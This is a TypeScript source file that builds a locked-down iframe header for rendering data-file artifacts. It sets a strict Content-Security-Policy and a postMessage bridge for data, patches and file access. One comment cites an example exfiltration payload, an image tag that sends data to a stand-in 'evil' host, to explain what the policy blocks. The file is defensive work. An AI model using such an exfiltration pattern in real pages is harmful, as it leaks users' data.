/**
 * Header injected at the top of an artifact renderer iframe's `srcDoc`, and the
 * `postMessage` helpers the parent `ArtifactViewer` uses to broker data both
 * ways. Sibling of `preview-iframe-header.ts` (HTML code-block previews), but
 * for a DIFFERENT trust posture.
 *
 * The renderer is author/agent-supplied and runs in a `sandbox="allow-scripts"`
 * (null-origin) iframe. Unlike the code-block preview — which keeps its network
 * surface open so embeds can fetch tiles/fonts — the artifact renderer is
 * INJECTED with the contents of a data file, so its CSP is locked to `connect-src
 * 'none'` and `img-src data: blob:` only: no external network at all, closing the
 * data-exfiltration channel. The renderer reaches the outside world exclusively
 * through the `window.ok` bridge (below), which the parent broker mediates.
 *
 * Bridge API exposed on `window.ok` inside the iframe:
 *   - `ok.onData(cb)`         — receive the parsed data (called immediately with
 *                               the latest value, then on every external/self change)
 *   - `ok.onError(cb)`        — parent-reported errors (invalid patch, bad data)
 *   - `ok.patch(ops)`         — RFC-6902 JSON-Patch ops → written back to the file
 *   - `ok.setData(value)`     — replace the whole value → written back
 *   - `ok.readFile(path)`     — Promise<string> (repo-wide, broker-mediated)
 *   - `ok.writeFile(path,txt)`— Promise<void>
 *   - `ok.listFiles()`        — Promise<string[]>
 *
 * All traffic is `postMessage` (never network) and every inbound message is
 * validated `e.source === parent`.
 */

import { PREVIEW_THEME_TOKENS } from '@inkeep/open-knowledge-core';

/** The reader's resolved app theme, baked into the renderer iframe's `srcDoc`. */
export type ArtifactTheme = 'light' | 'dark';

// ─── Message keys ───────────────────────────────────────────────────────────
// parent → iframe
const ARTIFACT_DATA_KEY = 'okArtifactData';
const ARTIFACT_THEME_KEY = 'okArtifactTheme';
const ARTIFACT_FS_RESPONSE_KEY = 'okArtifactFsResponse';
const ARTIFACT_ERROR_KEY = 'okArtifactError';
// iframe → parent
const ARTIFACT_PATCH_KEY = 'okArtifactPatch';
const ARTIFACT_SET_DATA_KEY = 'okArtifactSetData';
const ARTIFACT_FS_REQUEST_KEY = 'okArtifactFsRequest';

export interface ArtifactDataMeta {
  /** `self` = echo of an edit made in this renderer; `external` = disk/agent edit. */
  origin: 'self' | 'external';
  path: string;
  format: string;
}

export type ArtifactFsOp = 'read' | 'write' | 'list';

export interface ArtifactFsRequest {
  id: string;
  op: ArtifactFsOp;
  path?: string;
  content?: string;
}

// ─── Parent → iframe message builders ───────────────────────────────────────

export function buildArtifactDataMessage(data: unknown, meta: ArtifactDataMeta) {
  return { [ARTIFACT_DATA_KEY]: { data, meta } };
}

export function buildArtifactThemeMessage(theme: ArtifactTheme) {
  return { [ARTIFACT_THEME_KEY]: theme };
}

export function buildArtifactErrorMessage(message: string) {
  return { [ARTIFACT_ERROR_KEY]: { message } };
}

export function buildArtifactFsResponseMessage(
  id: string,
  ok: boolean,
  result: unknown,
  error?: string,
) {
  return { [ARTIFACT_FS_RESPONSE_KEY]: { id, ok, result, error } };
}

// ─── iframe → parent message parsers (validate untrusted renderer input) ─────

function asRecord(data: unknown): Record<string, unknown> | null {
  return typeof data === 'object' && data !== null ? (data as Record<string, unknown>) : null;
}

/** Read a JSON-Patch message. Returns the ops array, or null. Shape only —
 *  op validity is checked by `applyJsonPatch` when applied. */
export function parseArtifactPatchMessage(data: unknown): unknown[] | null {
  const rec = asRecord(data);
  const payload = rec && asRecord(rec[ARTIFACT_PATCH_KEY]);
  const ops = payload?.ops;
  return Array.isArray(ops) ? ops : null;
}

/** Read a whole-value replace message. Returns `{ value }`, or null. */
export function parseArtifactSetDataMessage(data: unknown): { value: unknown } | null {
  const rec = asRecord(data);
  const payload = rec && asRecord(rec[ARTIFACT_SET_DATA_KEY]);
  if (!payload || !('value' in payload)) return null;
  return { value: payload.value };
}

/** Read a filesystem request. Returns the validated request, or null. */
export function parseArtifactFsRequestMessage(data: unknown): ArtifactFsRequest | null {
  const rec = asRecord(data);
  const payload = rec && asRecord(rec[ARTIFACT_FS_REQUEST_KEY]);
  if (!payload) return null;
  const { id, op, path, content } = payload;
  if (typeof id !== 'string') return null;
  if (op !== 'read' && op !== 'write' && op !== 'list') return null;
  if ((op === 'read' || op === 'write') && typeof path !== 'string') return null;
  if (op === 'write' && typeof content !== 'string') return null;
  return {
    id,
    op,
    path: typeof path === 'string' ? path : undefined,
    content: typeof content === 'string' ? content : undefined,
  };
}

// ─── Injected header pieces ──────────────────────────────────────────────────

/**
 * Locked-down CSP. No external network of any kind (`connect-src 'none'`,
 * `img-src data: blob:` only) — the renderer holds injected file contents, so an
 * `<img src="https://evil/?d=…">` or `fetch()` exfil channel is closed. Inline
 * script/style are allowed (the bridge + renderer are inline); `'unsafe-eval'`
 * is deliberately absent. No import map here — JSX/TSX vendoring is a later
 * slice, so v1 renderers are self-contained HTML.
 */
const ARTIFACT_CSP =
  "default-src 'none'; " +
  "script-src 'unsafe-inline'; " +
  "style-src 'unsafe-inline'; " +
  'img-src data: blob:; ' +
  'font-src data:; ' +
  "connect-src 'none'; " +
  "form-action 'none'; base-uri 'none';";

function themeDecls(theme: ArtifactTheme): string {
  return PREVIEW_THEME_TOKENS.map((t) => `${t.name}:${t[theme]}`).join(';');
}

function themeTokenStyle(): string {
  return `<style>
:root{${themeDecls('light')};color-scheme:light}
:root.dark{${themeDecls('dark')};color-scheme:dark}
body{background:var(--background);color:var(--foreground);margin:0;font-family:system-ui,sans-serif}
</style>`;
}

/**
 * The inline bridge `<script>`. Exposes `window.ok`, buffers the latest data so
 * `onData` works regardless of registration order, and routes filesystem calls
 * through correlation-id request/response pairs. Only honors messages whose
 * source is the parent window (`e.source !== parent` dropped) so nothing in the
 * page can spoof data or fs responses.
 */
function artifactBridgeScript(theme: ArtifactTheme): string {
  const initialClass = theme === 'dark' ? "d.classList.add('dark');" : '';
  return (
    `<script>(function(){` +
    `var d=document.documentElement;${initialClass}` +
    `var latest=undefined,haveData=false,dataCbs=[],errCbs=[];` +
    `var fsSeq=0,fsPending={};` +
    `function post(m){parent.postMessage(m,'*');}` +
    `window.ok={` +
    `onData:function(cb){dataCbs.push(cb);if(haveData){try{cb(latest.data,latest.meta);}catch(_e){}}},` +
    `onError:function(cb){errCbs.push(cb);},` +
    `patch:function(ops){post({${JSON.stringify(ARTIFACT_PATCH_KEY)}:{ops:ops}});},` +
    `setData:function(value){post({${JSON.stringify(ARTIFACT_SET_DATA_KEY)}:{value:value}});},` +
    `readFile:function(path){return fsCall('read',path);},` +
    `writeFile:function(path,content){return fsCall('write',path,content);},` +
    `listFiles:function(){return fsCall('list');}` +
    `};` +
    `function fsCall(op,path,content){` +
    `var id='fs'+(++fsSeq);` +
    `return new Promise(function(resolve,reject){` +
    `fsPending[id]={resolve:resolve,reject:reject};` +
    `post({${JSON.stringify(ARTIFACT_FS_REQUEST_KEY)}:{id:id,op:op,path:path,content:content}});` +
    `});}` +
    `addEventListener('message',function(e){` +
    `if(e.source!==parent)return;` +
    `var m=e.data;if(!m||typeof m!=='object')return;` +
    `if(${JSON.stringify(ARTIFACT_DATA_KEY)} in m){` +
    `latest=m[${JSON.stringify(ARTIFACT_DATA_KEY)}];haveData=true;` +
    `for(var i=0;i<dataCbs.length;i++){try{dataCbs[i](latest.data,latest.meta);}catch(_e){}}return;}` +
    `if(${JSON.stringify(ARTIFACT_THEME_KEY)} in m){` +
    `var t=m[${JSON.stringify(ARTIFACT_THEME_KEY)}];` +
    `if(t==='dark'){d.classList.add('dark');}else if(t==='light'){d.classList.remove('dark');}return;}` +
    `if(${JSON.stringify(ARTIFACT_ERROR_KEY)} in m){` +
    `var msg=(m[${JSON.stringify(ARTIFACT_ERROR_KEY)}]||{}).message||'error';` +
    `for(var j=0;j<errCbs.length;j++){try{errCbs[j](msg);}catch(_e){}}return;}` +
    `if(${JSON.stringify(ARTIFACT_FS_RESPONSE_KEY)} in m){` +
    `var r=m[${JSON.stringify(ARTIFACT_FS_RESPONSE_KEY)}];var p=fsPending[r.id];if(!p)return;delete fsPending[r.id];` +
    `if(r.ok){p.resolve(r.result);}else{p.reject(new Error(r.error||'fs error'));}return;}` +
    `});` +
    `})();</script>`
  );
}

/**
 * Build the header prepended to a renderer's HTML in the iframe `srcDoc`: the
 * CSP `<meta>`, the theme-token `<style>`, and the bridge `<script>`.
 */
export function buildArtifactIframeHeader(theme: ArtifactTheme): string {
  return `<meta http-equiv="Content-Security-Policy" content="${ARTIFACT_CSP}">
${themeTokenStyle()}
${artifactBridgeScript(theme)}`;
}

/**
 * CSP for a JSX/TSX (module) renderer. Same lockdown as `ARTIFACT_CSP` but
 * `script-src` additionally allows `blob:` (the renderer module is imported as a
 * blob URL created inside the iframe) and the vendored-React origin (the import
 * map resolves `react`/`react-dom/client`/`react/jsx-runtime` to a module served
 * from there). `connect-src 'none'` still holds — module fetches are governed by
 * `script-src`, not `connect-src`, so there is still no data-exfiltration path.
 */
function artifactModuleCsp(scriptOrigin: string): string {
  return (
    "default-src 'none'; " +
    `script-src 'unsafe-inline' blob: ${scriptOrigin}; ` +
    "style-src 'unsafe-inline'; " +
    'img-src data: blob:; ' +
    'font-src data:; ' +
    "connect-src 'none'; " +
    "form-action 'none'; base-uri 'none';"
  );
}

/**
 * Full `srcDoc` for a JSX/TSX renderer. The transpiled module (`rendererCode`,
 * from `/api/artifact-renderer`, which emits `import { jsx } from
 * 'react/jsx-runtime'`) is embedded, turned into a blob URL INSIDE the iframe
 * (blob URLs are origin-scoped — a parent-created one is unreadable here), and
 * dynamic-imported. `react`/`react-dom/client`/`react/jsx-runtime` resolve via
 * the import map to the single vendored bundle at `reactRuntimeUrl`. The default
 * export is mounted as `<Component data patch setData />` and re-rendered on
 * every `ok.onData`. The bridge script runs first (classic), so `window.ok`
 * exists before the deferred module shim; the import map precedes the module
 * script as required.
 */
export function buildArtifactModuleIframeHeader(
  theme: ArtifactTheme,
  reactRuntimeUrl: string,
  rendererCode: string,
): string {
  const scriptOrigin = new URL(reactRuntimeUrl).origin;
  const importMap = JSON.stringify({
    imports: {
      react: reactRuntimeUrl,
      'react/jsx-runtime': reactRuntimeUrl,
      // bun (tier-2) emits the development JSX runtime; the vendored bundle
      // aliases jsxDEV → jsx so both runtimes resolve to the one instance.
      'react/jsx-dev-runtime': reactRuntimeUrl,
      'react-dom/client': reactRuntimeUrl,
    },
  });
  // Everything runs inside one async try/catch with DYNAMIC imports (resolved via
  // the import map) so any load failure — vendored React unreachable, renderer
  // transpile/import error, missing default export — surfaces as visible text
  // rather than a silent blank. Static imports would throw before the handler.
  const mountShim =
    `<script type="module">` +
    `(async function () {` +
    `const __el = document.getElementById('ok-root');` +
    `try {` +
    `const React = (await import('react')).default;` +
    `const { createRoot } = await import('react-dom/client');` +
    `const __code = ${JSON.stringify(rendererCode)};` +
    `const __mod = await import(URL.createObjectURL(new Blob([__code], { type: 'text/javascript' })));` +
    `const __Component = __mod.default;` +
    `if (typeof __Component !== 'function') { __el.textContent = 'Renderer has no default-exported component.'; return; }` +
    `const __root = createRoot(__el);` +
    `const __render = function (data) { try { __root.render(React.createElement(__Component, { data: data, patch: window.ok.patch, setData: window.ok.setData })); } catch (e) { __el.textContent = 'Render error: ' + ((e && e.message) || e); } };` +
    `window.ok.onData(function (data) { __render(data); });` +
    `} catch (e) { __el.textContent = 'Renderer failed to load: ' + ((e && e.message) || e); }` +
    `})();` +
    `</script>`;
  return `<meta http-equiv="Content-Security-Policy" content="${artifactModuleCsp(scriptOrigin)}">
${themeTokenStyle()}
${artifactBridgeScript(theme)}
<script type="importmap">${importMap}</script>
<div id="ok-root"></div>
${mountShim}`;
}
